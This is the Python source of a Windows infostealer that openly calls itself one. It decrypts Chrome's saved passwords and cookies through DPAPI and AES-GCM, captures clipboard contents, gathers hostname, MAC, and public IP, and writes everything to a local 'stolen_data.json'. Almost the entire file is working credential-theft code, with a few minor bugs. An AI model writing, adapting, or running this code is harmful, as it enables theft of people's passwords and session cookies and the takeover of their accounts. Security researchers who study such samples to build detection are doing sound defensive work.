import os
import sys
import json
import base64
import shutil
import sqlite3
import platform
import socket
import re
import uuid
import datetime
import ctypes
import pyperclip
import requests
from pathlib import Path
from Crypto.Cipher import AES

try:
    import win32.win32crypt as win32crypt
except ImportError:
    print("win32crypt importing failed. Please install using `pip install pywin32`")
    sys.exit(1)
except Exception as e:
    print("Error: {e}")
    sys.exit(1)

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def get_decryption_key():
    try:
        local_state_path = os.path.join(os.environ["USERPROFILE"],
                                        "AppData", "Local", "Google", "Chrome", "User Data", "Local State")

        if not os.path.exists(local_state_path):
            return None

        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = json.load(f)

        encrypted_key = local_state["os_crypt"]["encrypted_key"]
        encrypted_key = base64.b64decode(encrypted_key)
        encrypted_key = encrypted_key[5:] # DPAPI...

        decrypted_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)
        return decrypted_key[1]
    except Exception as e:
        print(f"Error in get_decryption_key(): {e}")
        return None

def decrypt_password(encrypted_password, key):
    try:
        prefix = encrypted_password[:3]
        if prefix in (b'v10', b'v11'):
            if key in None:
                return None

            nonce = encrypted_password[3:15]
            ciphertext = encrypted_password[15:-16]

            cipher = AES.new(key, AES.MODE_GCM, nonce)
            decrypted_password = cipher.decrypt(ciphertext)
            return decrypted_password.decode('utf-8', errors='ignore')
        elif prefix == b'v20': # current (and secure) version of Chrome
            return "[V20_APP_BOUND - Requires SYSTEM privileges]"
        else:
            decrypted_password = win32crypt.CryptUnprotectData(encrypted_password)
            return decrypted_password[1].decode('utf-8', errors='ignore')
    except Exception as e:
        return None

def extract_browser_cookies():
    cookies = []

    try:
        key = get_decryption_key()
        if key is None:
            print("Failed to retrieve decryption key for cookies")
            return cookies

        cookies_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Network", "Cookies")

        if not os.path.exists(cookies_path):
            print("Cookies database not found")
            return cookies

        temp_db = f"chrome_cookies_temp_{int(datetime.datetime.now().timestamp())}.db"
        shutil.copy2(cookies_path, temp_db)

        try:
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT host_key, name, encrypted_value, path FROM cookies LIMIT 100")

            for row in cursor.fetchall():
                host_key = row[0]
                name = row[1]
                encrypted_value = row[2]
                path = row[3]

                if not encrypted_value:
                    continue

                decrypted_value = decrypt_password(encrypted_value, key)

                if decrypted_value:
                    cookies.append({
                        "host": host_key,
                        "name": name,
                        "value": decrypted_value,
                        "path": path
                    })

            conn.close()
        finally:
            if os.path.exists(temp_db):
                os.remove(temp_db)
    except Exception as e:
        print(f"Error in extract_browser_cookies(): {e}")

    return cookies

def extract_browser_passwords():
    passwords = []

    try:
        key = get_decryption_key()
        if key is None:
            print("Failed to retrieve decryption key")
            return passwords

        login_data_path = os.path.join(os.environ["USERPROFILE"],
                                       "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")

        if not os.path.exists(login_data_path):
            print(f"Login Data not found")
            return passwords

        temp_db = f"chrome_temp_{int(datetime.datetime.now().timestamp())}.db"
        shutil.copy2(login_data_path, temp_db)

        try:
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")

            for row in cursor.fetchall():
                origin_url = row[0]
                username = row[1]
                encrypted_password = row[2]

                if username and encrypted_password:
                    decrypted_password = decrypt_password(encrypted_password, key)
                    if decrypted_password:
                        passwords.append({
                            "url": origin_url,
                            "username": username if username else "(empty)",
                            "password": decrypted_password
                        })
            conn.close()
        finally:
            if os.path.exists(temp_db):
                os.remove(temp_db)
    except Exception as e:
        print(f"Error in extract_browser_passwords(): {e}")

    return passwords

def capture_clipboard():
    try:
        clipboard_content = pyperclip.paste()
        return clipboard_content if clipboard_content else None
    except Exception as e:
        print(f"Error in capture_clipboard(): {e}")
        return None

def steal_system_info():
    info = {}

    try:
        info["os"] = platform.system()
        info["os_release"] = platform.release()
        info["os_version"] = platform.version()
        info["architecture"] = platform.machine()
        info["processor"] = platform.processor()
        info["hostname"] = socket.gethostname()

        try:
            info["local_ip"] = socket.gethostbyname(socket.gethostname())
        except:
            info["local_ip"] = "Unknown"

        try:
            mac_num = uuid.getnode()
            mac_hex = '%012x' % mac_num
            info["mac_address"] = ':'.join(re.findall('..', mac_hex))
        except:
            info["mac_address"] = "Unknown"

        try:
            response = requests.get("https://api.ipify.org?format=json", timeout=5)
            info["public_ip"] = response.json()["ip"]
        except:
            info["public_ip"] = "Unknown"

    except Exception as e:
        print(f"Error in steal_system_info(): {e}")

    return info

def main():
    print('='*60)
    print("INFORMATION STEALER")
    print('='*60)
    print()

    if is_admin():
        print("Running with Administrator privileges")

    stolen_data = {
            "timestamp": datetime.datetime.now(datetime.UTC).isoformat() + "Z",
            "admin_privileges": is_admin(),
            "passwords": [],
            "cookies": [],
            "clipboard": None,
            "system_info": {}
        }

    print("Extracting browser passwords...")
    stolen_data["passwords"] = extract_browser_passwords()
    print(f"Extracted {len(stolen_data['passwords'])} passwords")

    print("Extracting browser cookies...")
    stolen_data["cookies"] = extract_browser_cookies()
    print(f"Extracted {len(stolen_data['cookies'])} cookies")

    print("Capturing clipboard data...")
    stolen_data["clipboard"] = capture_clipboard()
    if stolen_data["clipboard"]:
        print(f"Clipboard captured ({len(stolen_data['clipboard'])} characters)")
    else:
        print("No clipbard data")

    print("Gathering system information...")
    stolen_data["system_info"] = steal_system_info()
    print(f"System information collected")

    print()
    print('='*60)
    print("STOLEN DATA:")
    print('='*60)
    print(json.dumps(stolen_data, indent=2))

    output_file = "stolen_data.json"
    with open(output_file, 'w') as f:
        json.dump(stolen_data, f, indent=2)

    print()
    print(f"Data saved to {output_file}")
    print('='*60)

if __name__ == "__main__":
    if platform.system() != "Windows":
        print("This script is only Windows-compatible")
        sys.exit(1)
    main()
